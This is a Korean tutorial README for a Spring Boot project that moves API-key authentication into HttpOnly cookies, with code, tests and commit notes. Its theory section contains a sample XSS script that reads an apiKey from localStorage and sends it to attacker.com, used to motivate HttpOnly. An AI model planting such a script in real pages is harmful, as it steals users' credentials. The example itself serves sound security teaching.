- **Postman 인증 상속 복습 (26강)**: `회원` 폴더는 No Auth. `내 정보` 만 요청 수준에서 Bearer 를 지정해 덮어쓰고, `내 정보 - 인증 없음` 은 폴더를 상속해 헤더 없이 갑니다.

**확인**
- `./gradlew test` — 62개 통과 (회원 테스트 2개 추가)
- Postman CLI — requests 18 · assertions 19 · failed 0

## 2부 · HTTP ONLY 쿠키 — 왜 쿠키인가 (41~47강)

> 41~47강은 설명 강의(코드 변경 없음). 035~038 의 배경입니다.

지금까지 apiKey 는 **클라이언트가 직접** 들고 다녔습니다. Postman 은 콜렉션 변수에, 앱은 메모리에.
그런데 **브라우저(웹 화면)** 라면 어디에 둘까요?

**1) 일반 변수 → 로컬 스토리지 (41강)**

| 저장 위치 | 새로고침·페이지 이동 | 브라우저 재시작 |
|---|---|---|
| JS 변수 (`let apiKey`) | 사라짐 → 매번 다시 로그인 | 사라짐 |
| `localStorage` | 유지 | 유지 |

그래서 흔히 `localStorage.setItem("apiKey", ...)` 하고, 요청마다 `Authorization: Bearer ${localStorage.getItem("apiKey")}` 를 **손으로** 붙입니다.

**2) XSS — 로컬 스토리지의 약점 (42~43강)**

XSS(Cross Site Scripting) = 공격자가 남의 화면에 **스크립트를 심는** 공격. 예를 들어 글 본문에:

```html
안녕하세요. 이번 겨울 너무 좋네요!! ^ ^
<script>
  const apiKey = localStorage.getItem('apiKey');                         // 로그인한 사람이면 apiKey 가 있다
  if (apiKey) new Image().src = `https://attacker.com/steal?apiKey=${apiKey}`;   // 해커 서버로 전송
</script>
```

- 타임리프 `th:text`, 리액트 `{content}` 는 기본으로 HTML 을 escape 해서 막아 줍니다.
- 하지만 글 본문에 **굵게·색·이미지**를 허용하려면 escape 를 끄고(`th:utext`, `dangerouslySetInnerHTML`) 필터링에 의존하게 되고, **필터에는 허점이 생기기 마련**입니다.
- 43강 시나리오: 해커가 필터의 허점으로 5번 글에 스크립트를 심음 → 로그인 안 한 11번 회원은 apiKey 가 없어 무사 → 로그인한 1·7·9번 회원이 글을 보는 순간 apiKey 가 해커에게 → **해커가 셋을 사칭**.

로컬 스토리지는 **자바스크립트로 읽을 수 있다**는 것 자체가 약점입니다.

**3) 쿠키 vs 로컬 스토리지 (44~45강)**

| | 쿠키 | 로컬 스토리지 |
|---|---|---|
| 프론트(JS)에서 조작 | 가능 (**HttpOnly 쿠키는 불가**) | 가능 |
| 백엔드에서 조작 | 가능 (`Set-Cookie` 응답 헤더) | 불가 |
| 요청 시 전송 | **브라우저가 자동으로** `Cookie` 헤더에 | 직접 헤더에 넣어야 함 |
| 용량 | 4KB | 5~10MB |
| 만료 | 설정 가능 | 영구 |

```js
// 로컬 스토리지: 매 요청마다 직접
fetch("/api/v1/posts/1", { headers: { Authorization: `Bearer ${localStorage.getItem("apiKey")}` } });

// 쿠키: 아무것도 안 해도 브라우저가 Cookie 헤더를 붙인다 (도메인이 다르면 credentials: "include")
fetch("/api/v1/posts/1", { credentials: "include" });
```

**4) HttpOnly 쿠키 (46강)** — 만들 때 `HttpOnly` 를 붙이면 **자바스크립트로는 절대 못 꺼내는** 금고 속 쿠키가 됩니다. 그래도 브라우저는 요청마다 자동으로 보냅니다.

> HttpOnly 쿠키 = 로컬 스토리지의 **영속성** + 쿠키의 **자동 전송** + JS 로 못 읽는 **XSS 방어**

**5) 그래서 둘 다 받는다 (47강)** — 앱(모바일·데스크톱)은 브라우저가 아니라 쿠키가 잘 동작하지 않으므로 `Authorization` 헤더, 웹은 쿠키.
서버가 **둘 다** 받으면 어떤 클라이언트든 같은 API 를 씁니다. → 035~038 에서 구현

| 단계 | 내용 |
|---|---|
| 035 (48강) | 로그인 성공 시 서버가 `apiKey` 쿠키를 만든다 |
| 036 (49~50강) | 쿠키에 `Path=/`, `HttpOnly` |
| 037 (51강) | 인증할 때 헤더가 없으면 쿠키를 본다 |
| 038 (52강) | `getActor` 정리 (`getHeader`, `getCookieValue`) |

## 035 · 로그인 성공 시 apiKey 쿠키 (Rq.setCookie)

> 변경분: [`034...035`](https://github.com/zoek1211/auth/compare/034...035) · 강의 48강

로그인 응답에 `Set-Cookie: apiKey=...` 헤더를 추가합니다. 브라우저는 이걸 받으면 저장해 두고 이후 요청에 자동으로 실어 보냅니다.
응답 본문의 `apiKey` 는 그대로 둡니다. (쿠키를 못 쓰는 앱 클라이언트용)

스프링 MVC 에서는 요청마다 `HttpServletRequest`(받은 편지)와 `HttpServletResponse`(보낼 편지)가 **한 쌍**으로 생깁니다. 쿠키는 보낼 편지에 붙입니다.

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/035/src/main/java/com/back/global/rq/Rq.java) — `HttpServletResponse resp` 주입, `setCookie(name, value)`
- [`ApiV1MemberController.login`](https://github.com/zoek1211/auth/blob/035/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — 비밀번호 확인 후 `rq.setCookie("apiKey", member.getApiKey())`
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/035/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java)
  - t4 로그인 성공: 쿠키 값 = apiKey, 그리고 **남은 문제를 그대로 고정** — `path == null`, `httpOnly == false`
  - t5·t6 로그인 실패: `cookie().doesNotExist("apiKey")`

**핵심 코드**

```java
// Rq (035)
private final HttpServletResponse resp;   // req 와 같은 원리: "현재 요청의 응답"으로 연결되는 프록시

public void setCookie(String name, String value) {
    Cookie cookie = new Cookie(name, value);
    resp.addCookie(cookie);                // → 응답 헤더 Set-Cookie: name=value
}
```

```java
// ApiV1MemberController.login (035)
if (!member.getPassword().equals(reqBody.password()))
    throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

rq.setCookie("apiKey", member.getApiKey());   // 인증에 성공한 뒤에만
```

**실행 확인** — curl 의 쿠키 저장소(`-c`/`-b`)는 브라우저처럼 경로 규칙을 지킵니다

![curl: 로그인 응답 Set-Cookie, jar 에 저장된 경로 /api/v1/members/, /me 에는 Cookie 가 붙고 /posts 에는 안 붙음](docs/images/curl-set-cookie.png)

![브라우저 콘솔: 로그인 후 document.cookie 로 apiKey 가 읽힌다](docs/images/browser-cookie-readable.png)

**코드 읽기**
- **왜 컨트롤러가 아니라 Rq 에?** 강사는 48강에서 컨트롤러에 `new Cookie` + `resp.addCookie` 를 쓴 뒤(048-2) Rq 로 옮깁니다(048-3).
  쿠키 만들기는 컨트롤러 수준의 보일러플레이트 = 34강에서 정한 Rq 의 역할. 이 저장소는 처음부터 Rq 에 둡니다.
- **싱글톤 Rq 에 `HttpServletResponse` 를 주입해도 되나?** 029 의 `req` 와 같습니다. 스프링이 응답도 "현재 요청의 응답"으로 연결하는 프록시로 주입합니다.
- **남은 문제 ① Path**: Path 를 안 주면 브라우저는 **응답한 URL 의 디렉터리**(`/api/v1/members/`)를 경로로 삼습니다. 그래서 `/api/v1/members/me` 에는 쿠키가 가지만 `/api/v1/posts` 에는 안 갑니다. (스크린샷 3번)
- **남은 문제 ② HttpOnly**: 아직 `document.cookie` 로 읽힙니다. 로컬 스토리지보다 나아진 게 없습니다. (두 번째 스크린샷)
- 이 두 문제를 t4 에 `isNull()` / `isFalse()` 로 **그대로 고정**해 두고, 036 에서 기대값을 뒤집습니다.

**확인**
- `./gradlew test` — 62개 통과
- Postman CLI — requests 18 · assertions 19 · failed 0

## 036 · 쿠키에 Path=/, HttpOnly

> 변경분: [`035...036`](https://github.com/zoek1211/auth/compare/035...036) · 강의 49~50강

035 의 남은 문제 두 가지를 쿠키 속성 두 줄로 해결합니다.

| 속성 | 035 | 036 | 효과 |
|---|---|---|---|
| `Path` | 없음 → `/api/v1/members/` | `/` | 이 사이트의 **모든 요청**에 쿠키가 동행 (50강) |
| `HttpOnly` | 없음 | 있음 | `document.cookie` 로 못 읽음 → XSS 로 탈취 불가 |

```
Set-Cookie: apiKey=3c62e609-...; Path=/; HttpOnly
```

**바꾼 점**
- [`Rq.setCookie`](https://github.com/zoek1211/auth/blob/036/src/main/java/com/back/global/rq/Rq.java) — `cookie.setPath("/")`, `cookie.setHttpOnly(true)`
- [`ApiV1MemberControllerTest.t4`](https://github.com/zoek1211/auth/blob/036/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) — 035 에서 고정해 둔 `path == null`, `httpOnly == false` 를 `"/"`, `true` 로 뒤집음

**핵심 코드**

```java
// Rq.setCookie (036)
Cookie cookie = new Cookie(name, value);
cookie.setPath("/");          // 없으면 응답한 URL 의 디렉터리가 경로 → 다른 API 로는 안 감
cookie.setHttpOnly(true);     // JS 로 못 읽는다. 브라우저는 여전히 자동으로 보낸다
resp.addCookie(cookie);
```

**실행 확인**

![curl: Set-Cookie 에 Path=/; HttpOnly, /me·/posts·/comments 모두 Cookie 헤더 동행](docs/images/curl-set-cookie-httponly.png)

![브라우저 콘솔: document.cookie 는 빈 문자열, 쿠키 저장소에는 httpOnly=true 로 저장](docs/images/browser-cookie-httponly.png)

![Postman CLI 쿠키 저장소: 로그인 때 생성된 apiKey 쿠키가 이후 요청에 쓰임](docs/images/postman-cookie-jar.png)

**코드 읽기**
- **035 와 비교**: 같은 브라우저 콘솔에서 035 는 `"apiKey=..."`, 036 은 `""`. 쿠키는 그대로 있는데(저장소에 `httpOnly=true`) 자바스크립트만 못 봅니다.
  42~43강의 XSS 스크립트(`new Image().src = ... + document.cookie`)를 심어도 apiKey 가 빠져나가지 않습니다.
- **50강 — 이제 어떤 요청이든 apiKey 쿠키가 동행합니다.** 브라우저·curl jar·Postman 모두 로그인 응답의 `Set-Cookie` 를 저장하고, `Path=/` 이므로 글·댓글 요청에도 `Cookie: apiKey=...` 를 붙입니다.
  하지만 **서버는 아직 쿠키를 읽지 않습니다.** 인증은 여전히 `Authorization` 헤더만 봅니다. → 037
- **HttpOnly 가 XSS 를 완전히 막는 건 아니다**: 스크립트가 apiKey 를 **훔쳐 가지는** 못하지만, 피해자의 브라우저 안에서 `fetch` 를 부르면 쿠키가 자동으로 붙어 **그 자리에서** 요청을 보낼 수는 있습니다.
  XSS 자체를 막는 escape·필터링은 여전히 필요하고, 이 저장소 강의 범위 밖입니다.
- 이 저장소는 `Secure`(HTTPS 에서만 전송), `SameSite`, `Max-Age` 를 아직 지정하지 않습니다. (강의 범위 밖 — SPEC-V3 Out of Scope)

**확인**
- `./gradlew test` — 62개 통과
- Postman CLI — requests 18 · assertions 19 · failed 0

## 037 · 인증 시 헤더가 없으면 apiKey 쿠키 사용

> 변경분: [`036...037`](https://github.com/zoek1211/auth/compare/036...037) · 강의 51강

036 에서 쿠키는 이미 모든 요청에 실려 오고 있습니다. 서버가 그걸 **읽기만** 하면 됩니다.
`Rq.getActor()` 한 곳만 바꾸면, 인증을 쓰는 7개 API(글·댓글 작성·수정·삭제, 내 정보)가 모두 쿠키로 동작합니다.

```mermaid
flowchart TD
    A[getActor] --> B{Authorization 헤더 있음?}
    B -- 예 --> C{Bearer 로 시작?}
    C -- 아니오 --> E2[401-2]
    C -- 예 --> K[apiKey = Bearer 뒤]
    B -- 아니오 --> D[apiKey = apiKey 쿠키 값 or 빈 문자열]
    K --> F{apiKey 비었음?}
    D --> F
    F -- 예 --> E1[401-1 로그인 후 이용해주세요.]
    F -- 아니오 --> G{그 키의 회원?}
    G -- 없음 --> E3[401-3]
    G -- 있음 --> OK[actor]
```

**바꾼 점**
- [`Rq.getActor`](https://github.com/zoek1211/auth/blob/037/src/main/java/com/back/global/rq/Rq.java) — 헤더가 있으면 헤더(형식 오류는 401-2), 없으면 `req.getCookies()` 에서 `apiKey`. 둘 다 없으면 401-1
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/037/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java)
  - t10 쿠키만으로 내 정보 200 (강사 051 의 t4) / t11 쿠키 키가 틀리면 401-3
  - t12 **헤더·쿠키 둘 다 → 헤더 우선** / t13 헤더 형식이 틀리면 쿠키가 맞아도 401-2
  - t14 로그인 응답의 쿠키를 그대로 다음 요청에 (브라우저 흐름)
- [`ApiV1PostControllerTest.t22`](https://github.com/zoek1211/auth/blob/037/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) — 쿠키만으로 글 작성, 작성자 = 쿠키 주인
- Postman
  - `회원 / 내 정보 - 쿠키로 인증 (51강)` 추가 (Authorization 헤더 없음 → 쿠키로 200)
  - `내 정보 - 인증 없음`, `작성 - 쿼리스트링 apiKey` 는 Pre-request 에서 `pm.cookies.jar().unset(...)` 으로 쿠키를 지운 뒤 전송

**핵심 코드**

```java
// Rq.getActor (037)
String apiKey;
String headerAuthorization = req.getHeader("Authorization");

if (headerAuthorization != null && !headerAuthorization.isBlank()) {
    // ① 헤더가 있으면 헤더만. 형식이 틀리면 쿠키로 넘어가지 않는다
    if (!headerAuthorization.startsWith("Bearer "))
        throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
    apiKey = headerAuthorization.substring("Bearer ".length()).trim();
} else {
    // ② 헤더가 없으면 쿠키 (51강)
    apiKey = "";
    Cookie[] cookies = req.getCookies();     // 쿠키가 하나도 없으면 null! → 052 에서 Optional 로 정리
    if (cookies != null) {
        for (Cookie cookie : cookies) {
            if ("apiKey".equals(cookie.getName())) {
                apiKey = cookie.getValue();
                break;
            }
        }
    }
}

if (apiKey == null || apiKey.isBlank())
    throw new ServiceException("401-1", "로그인 후 이용해주세요.");
```

**실행 확인**

![브라우저 콘솔: 로그인 전 401-1, 로그인 후 document.cookie 는 비어 있지만 헤더 없이 내 정보 200·글 작성 201](docs/images/browser-cookie-auth.png)

Postman 은 브라우저처럼 쿠키 저장소를 가져서, 51강을 구현하자마자 "인증 없음" 확인 요청 두 개가 **쿠키로 인증돼 버렸습니다**. (50강 "어떠한 요청이라도 apiKey 쿠키가 동행")

![Postman CLI 수정 전: 인증 없음 요청이 200/201 로 통과해 실패 2](docs/images/postman-cli-cookie-leak.png)

![Postman CLI 수정 후: 쿠키로 인증 요청 추가, 인증 없음 요청은 쿠키를 지우고 401-1 — requests 19 · assertions 20 · failed 0](docs/images/postman-cli-cookie-auth.png)

**코드 읽기**
- **헤더 우선인 이유**: 헤더를 보낸 클라이언트는 그걸로 인증하려는 것입니다. 헤더가 틀렸는데 쿠키로 몰래 성공시키면 클라이언트 버그가 가려집니다. 그래서 t13 은 401-2.
- **`req.getCookies()` 는 null 을 돌려줄 수 있다**: 쿠키가 하나도 없는 요청(curl, 앱)에서 `for (Cookie c : null)` 은 NPE. 서블릿 API 의 오래된 약속입니다. → 052 에서 `Optional` 로.
- **`Bearer ` 만 있고 키가 빈 경우**: 033 에서는 빈 문자열로 회원을 찾아 401-3 이었는데, 이제 "비었으면 401-1" 검사를 헤더·쿠키 공통으로 하므로 401-1 이 됩니다. (강사 코드와 같음)
- **컨트롤러는 한 줄도 안 바뀌었다**: 026 에서 인증을 `Rq` 로 모아 둔 보람. `t22`(글 작성)도, `me` 도, 댓글도 그대로 쿠키를 지원합니다.
- **이제 웹 클라이언트는 apiKey 를 만질 일이 없다**: 로그인 → 브라우저가 HttpOnly 쿠키 저장 → 이후 `fetch` 에 자동 동행. 자바스크립트가 apiKey 를 모르니 XSS 로 빼낼 수도 없습니다. (첫 스크린샷)

**확인**
- `./gradlew test` — 68개 통과 (회원 5 + 글 1 추가)
- Postman CLI 2회 연속 — requests 19 · assertions 20 · failed 0

## 038 · getActor 리팩토링: Rq.getHeader / Rq.getCookieValue

> 변경분: [`037...038`](https://github.com/zoek1211/auth/compare/037...038) · 강의 52강

037 의 `getActor` 에는 "인증 규칙"과 "요청에서 값 꺼내기(null 처리, 쿠키 배열 뒤지기)"가 섞여 있습니다.
꺼내기를 두 개의 작은 메서드로 빼서 `getActor` 에는 규칙만 남깁니다. **동작은 그대로**입니다.

| 강사 커밋 | 내용 | 이 저장소 |
|---|---|---|
| `052` | `req.getCookies()` null 체크를 `Optional` 로 | `getCookieValue` 안에 |
| `052-2` | 쿠키 탐색을 `Rq.getCookieValue(name, default)` 로 | 〃 |
| `052-3` | 헤더 null·빈 값 처리를 `Rq.getHeader(name, default)` 로 | `getHeader` |

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/038/src/main/java/com/back/global/rq/Rq.java) — `getHeader`, `getCookieValue` (private), `getActor` 가 둘을 사용
- [`RqTest`](https://github.com/zoek1211/auth/blob/038/src/test/java/com/back/global/rq/RqTest.java) — **리팩토링 안전망** 2개 추가 (037 코드에서 먼저 통과 확인 → 리팩토링 → 다시 통과)
  - t5 쿠키가 하나도 없는 요청(`getCookies() == null`) → NPE(500) 가 아니라 401-1
  - t6 다른 이름 쿠키만 / `apiKey` 빈 값 → 401-1, 같은 이름 쿠키가 여러 개면 첫 번째

**핵심 코드**

```java
// Rq.getActor (038) — 꺼내기는 위임하고 규칙만 남았다
String headerAuthorization = getHeader("Authorization", "");     // null·빈 값 → ""

if (!headerAuthorization.isBlank()) {
    if (!headerAuthorization.startsWith("Bearer "))
        throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
    apiKey = headerAuthorization.substring("Bearer ".length()).trim();
} else {
    apiKey = getCookieValue("apiKey", "");                         // 037 의 null 체크 + for 루프 11줄 → 1줄
}

if (apiKey.isBlank())
    throw new ServiceException("401-1", "로그인 후 이용해주세요.");
```

```java
// Rq (038)
private String getHeader(String name, String defaultValue) {
    return Optional
            .ofNullable(req.getHeader(name))               // 없으면 null → Optional.empty
            .filter(headerValue -> !headerValue.isBlank())
            .orElse(defaultValue);
}

private String getCookieValue(String name, String defaultValue) {
    return Arrays
            .stream(Optional.ofNullable(req.getCookies()).orElse(new Cookie[0]))   // null → 빈 배열
            .filter(cookie -> name.equals(cookie.getName()))
            .map(Cookie::getValue)
            .filter(value -> value != null && !value.isBlank())
            .findFirst()
            .orElse(defaultValue);
}
```

**실행 확인**

![RqTest 6개 통과: 싱글톤·프록시 4개 + 쿠키 없음(null)·다른 이름·빈 값·중복 쿠키](docs/images/rqtest-refactor.png)

**코드 읽기**
- **리팩토링 순서**: ① 지금 동작을 고정하는 테스트(t5·t6)를 **먼저** 037 코드에서 통과시키고 ② 코드를 바꾸고 ③ 같은 테스트가 다시 통과하는지 봅니다.
  컨트롤러 테스트들은 "헤더 있음/없음, 쿠키 있음"은 다루지만 "쿠키 배열이 null" 같은 경계는 다루지 않아서 Rq 에 직접 추가했습니다.
- **`Optional.ofNullable(x).orElse(기본값)`**: "없을 수도 있는 값"을 다루는 자바의 표준 방법. 호출하는 쪽에서 `!= null` 검사가 사라집니다.
  `getActor` 의 `headerAuthorization != null && !headerAuthorization.isBlank()` 가 `!headerAuthorization.isBlank()` 하나로 줄었습니다.
- **`name.equals(cookie.getName())` 순서**: 상수(파라미터)를 앞에 두면 `cookie.getName()` 이 null 이어도 NPE 가 나지 않습니다. (`"apiKey".equals(...)` 습관과 같은 이유)
- **왜 private?** 강사 코드와 같습니다. 지금은 `getActor` 만 씁니다. 다른 곳에서 필요해지면(예: 로그아웃에서 쿠키 읽기) 그때 공개합니다.
- 이것으로 `Rq` 가 하는 일: **현재 요청에서 actor 꺼내기**(헤더 → 쿠키) + **응답에 쿠키 심기**. 둘 다 컨트롤러 수준의 공통 기능입니다. (34강)

**확인**
- `./gradlew test` — 70개 통과 (RqTest 2개 추가)
- Postman CLI 2회 연속 — requests 19 · assertions 20 · failed 0

## 039 · 정리: V3 강의 코드와 다른 점

> 변경분: [`038...039`](https://github.com/zoek1211/auth/compare/038...039)

강사 저장소 [`052-3`](https://github.com/jhs512/p-14181-2/tree/052-3) 과 이 저장소 [`038`](https://github.com/zoek1211/auth/tree/038) 의 메인 코드(`Rq`, 엔티티, 컨트롤러 3개)를 주석을 빼고 비교했습니다.
**동작은 같습니다.** URL, 헤더·쿠키 처리 순서, resultCode, msg, 쿠키 속성이 일치하고, 다른 곳은 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소 태그(`029`~`038`)는 **커밋 일련번호**, 강사 태그(`035`~`052-3`)는 **강의 번호**입니다.

| 구분 | 강사 코드 (`035`~`052-3`) | 이 저장소 (`029`~`038`) |
|---|---|---|
| 35강 RqTest | (V2 에도 없음) | V2 의 RqTest 4개를 **싱글톤 계약으로 수정** — `rq` 는 실제 객체, `rq.req` 가 프록시, 요청 1·2·1 번갈아도 actor 가 섞이지 않음 |
| 36강 엔티티 권한 | 컨트롤러 → 엔티티 | 같음 + **`PostTest`·`PostCommentTest`** (스프링 없이 `new` 로 권한 규칙 테스트) |
| 38강 커밋 | `038-2` 에서 글·댓글 메시지를 한 번에 | 글(032)·댓글(033)로 나눠 강의 순서와 맞춤 |
| 37~39강 테스트 | 작성 401-1·401-3, `user3` 로 수정·삭제 403 | 같은 의도를 기존 테스트(`user2`/`user1`)에 반영 + 요청 × (401-1, 401-3, 403) **표의 빈 칸 8개** 추가, 모두 DB 불변 확인 |
| 40강 내 정보 테스트 | 성공 1개 | + apiKey·username 미노출, 인증 없음 401-1 |
| 48강 | 컨트롤러에 쿠키 코드(`048-2`) → Rq 로(`048-3`) | 처음부터 `Rq.setCookie` (커밋 1개). 테스트에 **남은 문제 고정**(`path == null`, `httpOnly == false`) → 036 에서 뒤집음, 로그인 실패 시 쿠키 없음 |
| 51강 쿠키 읽기 | 삼항 연산자 + 스트림 | `null` 체크 + **for 루프** → 52강(038)에서 강사와 같은 `Optional` + 스트림으로 (리팩토링 전후 비교가 잘 보이도록) |
| 51강 테스트 | 쿠키로 내 정보 1개 | + 쿠키 키 틀림 401-3, **헤더 우선**, 헤더 형식 오류면 쿠키가 맞아도 401-2, 로그인 응답 쿠키 그대로 재사용, 쿠키로 글 작성 |
| 52강 | 테스트 변경 없음 | **리팩토링 안전망** `RqTest` t5(`getCookies() == null`)·t6(다른 이름·빈 값·중복 쿠키)을 037 코드에서 먼저 통과시킨 뒤 리팩토링 |
| `getActor` 마지막 | `Member member = ...; return member;` | 바로 `return` (V2 와 같음) |
| 41~47·50강 (이론) | 코드 없음 | README 2부 이론 섹션 + 실제 화면: curl jar 로 Path 문제, 브라우저 `document.cookie` 035(보임)/036(안 보임), 쿠키만으로 `fetch` 인증, Swagger UI 쿠키 인증 |
| Postman | (GUI 설명) | 403-2·글 번호 메시지 반영, `내 정보`·`쿠키로 인증` 요청 추가, 쿠키 저장소 때문에 "인증 없음" 요청이 통과해 버리는 문제를 재현하고 Pre-request 로 쿠키 삭제 |
| 주석 | 거의 없음 | 강의 번호와 이유(싱글톤 + 프록시, 엔티티 규칙, Path·HttpOnly, 헤더 우선, null 함정) |

**계획 체크**: [`tasks/plan-v3.md`](tasks/plan-v3.md) 모두 완료 (push 는 요청 시)

**테스트 수 변화**: 47 (027) → 47 (029) → 52 (030) → 52 (031) → 55 (032) → 60 (033) → 62 (034) → 62 (035) → 62 (036) → 68 (037) → **70 (038)**

**Postman CLI**: requests 16 · assertions 17 (V2 끝) → **requests 19 · assertions 20 · failed 0** (2회 연속 실행)

**범위 밖 (후속 강의)**: 샘플 회원 apiKey = username(53~54강), 로그아웃·쿠키 삭제(55·59강), `@SecurityScheme`(56~57강), JWT 액세스 토큰(60강~),
쿠키 `Secure`·`SameSite`·`Max-Age`, 비밀번호 암호화, Spring Security

## 041 · 샘플 회원 apiKey = username

> 변경분: [`040...041`](https://github.com/zoek1211/auth/compare/040...041) · 강의 53강 · 강사 [`053`](https://github.com/jhs512/p-14181-2/tree/053)

V4 시작. 스펙은 [`SPEC-V4.md`](SPEC-V4.md), 계획은 [`tasks/plan-v4.md`](tasks/plan-v4.md) (`040`).

샘플 회원의 apiKey 가 UUID 라서 Postman·curl 로 테스트할 때마다 **로그인 → 응답에서 apiKey 복사 → 헤더에 붙여넣기**를 해야 했습니다.
샘플 회원 5명만 apiKey 를 username 과 같게 하면 `Authorization: Bearer user1` 이 곧 "user1 로 요청"이 됩니다.

**바꾼 점**
- [`Member`](https://github.com/zoek1211/auth/blob/041/src/main/java/com/back/domain/member/member/entity/Member.java) — `modifyApiKey(apiKey)`
- [`BaseInitData.work1`](https://github.com/zoek1211/auth/blob/041/src/main/java/com/back/global/initData/BaseInitData.java) — 5명 가입 후 `apiKey = username`
- 테스트 2개: `MemberServiceTest` t8(5명 모두 apiKey = username), `ApiV1MemberControllerTest` t15(`Bearer user1` 로 내 정보)

**핵심 코드**

```java
// BaseInitData.work1 (041)
List<Member> sampleMembers = List.of(
        memberService.join("system", "1234", "시스템"),
        ...
        memberService.join("user3", "1234", "유저3")
);

// save 를 다시 부르지 않는다: @Transactional 안에서 join 이 돌려준 엔티티는 영속 상태
// → 트랜잭션이 끝날 때 JPA 가 바뀐 필드를 찾아 UPDATE (변경 감지)
sampleMembers.forEach(member -> member.modifyApiKey(member.getUsername()));
```

```java
// Member (041) — @Setter 대신 이름 있는 변경 메서드
public void modifyApiKey(String apiKey) {
    this.apiKey = apiKey;
}
```

**실행 확인**

![Bearer user1 로 내 정보, Bearer user2 로 글 작성, 로그인 응답의 apiKey 도 user1](docs/images/curl-sample-apikey.png)

**코드 읽기**
- **변경 감지(dirty checking)**: `join` 안에서 `save` 한 엔티티를 그대로 들고 있다가 필드만 바꿨습니다. `work1` 이 `@Transactional` 이라 커밋 시점에 `UPDATE member SET api_key=...` 가 나갑니다.
  위 캡처에서 `modifyDate` 가 `createDate` 보다 조금 늦은 것이 그 UPDATE 의 흔적입니다. (`@LastModifiedDate`)
- **`@Setter` 를 안 쓴 이유**: 엔티티에 세터를 열면 어디서든 아무 값으로 바꿀 수 있습니다. `modifyApiKey` 처럼 의도가 드러나는 이름이면 호출하는 곳을 찾기도 쉽습니다. (강사 코드는 `import lombok.Setter` 만 남아 있고 쓰지는 않습니다)
- **반복문**: 강사 코드는 `memberSystem.modifyApiKey(memberSystem.getUsername());` 를 5번 씁니다. 규칙이 같으니 한 번만 썼습니다.
- **기존 `db_dev.mv.db` 가 있으면 반영되지 않습니다.** `work1` 은 회원이 이미 있으면 건너뜁니다 → 파일을 지우고 다시 실행하세요.

**남은 문제**
- 이 코드는 **운영 서버에서도** 실행됩니다. 운영 DB 의 admin apiKey 가 `admin` 이면 누구나 관리자로 요청할 수 있습니다. → 042

**확인**
- `./gradlew test` — 72개 통과 (2개 추가)
- bootRun → `Bearer user1` / `Bearer user2` 로 인증 (위 캡처)

## 042 · AppConfig: 운영 모드가 아닐 때만

> 변경분: [`041...042`](https://github.com/zoek1211/auth/compare/041...042) · 강의 54강 · 강사 [`054`](https://github.com/jhs512/p-14181-2/tree/054), [`054-2`](https://github.com/jhs512/p-14181-2/tree/054-2)

041 의 "apiKey = username" 은 **개발 편의 기능**입니다. 운영 서버에서 admin 의 apiKey 가 `admin` 이면 누구나 관리자로 요청할 수 있습니다.
실행 환경(프로필)을 확인하는 `AppConfig` 를 만들고, 운영이 아닐 때만 apiKey 를 바꿉니다.

**바꾼 점**
- [`AppConfig`](https://github.com/zoek1211/auth/blob/042/src/main/java/com/back/global/app/AppConfig.java) (신규) — `isDev / isTest / isProd / isNotProd` static 메서드, `Environment` 는 **static 필드 + `@Autowired` 세터**
- [`BaseInitData.work1`](https://github.com/zoek1211/auth/blob/042/src/main/java/com/back/global/initData/BaseInitData.java) — `if (AppConfig.isNotProd())` 일 때만 `modifyApiKey`
- [`AppConfigTest`](https://github.com/zoek1211/auth/blob/042/src/test/java/com/back/global/app/AppConfigTest.java) (신규) — test 프로필에서 `isTest`·`isNotProd` true, `isDev`·`isProd` false

**핵심 코드**

```java
// AppConfig (042)
@Configuration
public class AppConfig {
    private static Environment environment;

    @Autowired                                   // static 이 아닌 세터 → 스프링이 빈을 만들 때 호출
    public void setEnvironment(Environment environment) {
        AppConfig.environment = environment;     // 그 값을 static 필드에 옮겨 담는다
    }

    public static boolean isTest() {
        return environment.matchesProfiles("test");   // 강사 코드는 !matchesProfiles("test") (반대)
    }

    public static boolean isNotProd() {
        return !isProd();
    }
    ...
}
```

```java
// BaseInitData.work1 (042)
if (AppConfig.isNotProd())
    sampleMembers.forEach(member -> member.modifyApiKey(member.getUsername()));
```

**실행 확인** — 같은 `Bearer admin` 이 dev 에서는 200, prod 에서는 401-3

![dev: Bearer admin → 200-1 / prod: 401-3, 로그인 응답 apiKey 는 UUID](docs/images/curl-profile-prod.png)

**코드 읽기**
- **왜 static 메서드?** (54강) `if (AppConfig.isNotProd())` 는 주입 없이 어디서든 부를 수 있고, `environment.matchesProfiles("prod")` 보다 읽기 쉽습니다.
- **static 필드에는 `@Autowired` 가 안 먹는다**: 스프링은 **객체**에 주입합니다. static 필드는 클래스에 붙어 있어서 무시되고, 롬복 `@RequiredArgsConstructor` 도 static 필드를 생성자에 넣지 않습니다.
  그래서 **인스턴스 세터**(054-2) 또는 **생성자**(054)에서 static 필드에 직접 대입합니다. 이 저장소는 강사의 최종형인 세터를 썼습니다.
- **static 주입의 함정**: static 필드는 JVM 에 하나뿐입니다. 테스트에서 다른 프로필(`prod`)로 스프링 컨텍스트를 하나 더 띄우면 그 컨텍스트가 값을 **덮어써서**,
  캐시된 test 컨텍스트를 쓰는 다른 테스트까지 prod 로 보입니다. 그래서 prod 테스트는 만들지 않고 bootRun 으로 확인했습니다. (AppConfigTest Javadoc)
- **강사 코드와 다른 점 2가지** (SPEC-V4 Open Questions)
  - `isTest()` 가 강사 코드에서는 `!environment.matchesProfiles("test")` 입니다. 지금은 아무도 안 쓰지만 이름과 반대라 바르게 고치고 테스트로 고정했습니다.
  - 강사 `054` 의 `BaseInitData` 에는 admin~user3 의 `modifyApiKey` 가 **조건 없는 줄과 조건 있는 줄로 두 번** 남아 있어, 그대로면 운영에서도 바뀝니다. 이 저장소는 조건부 한 곳뿐입니다.
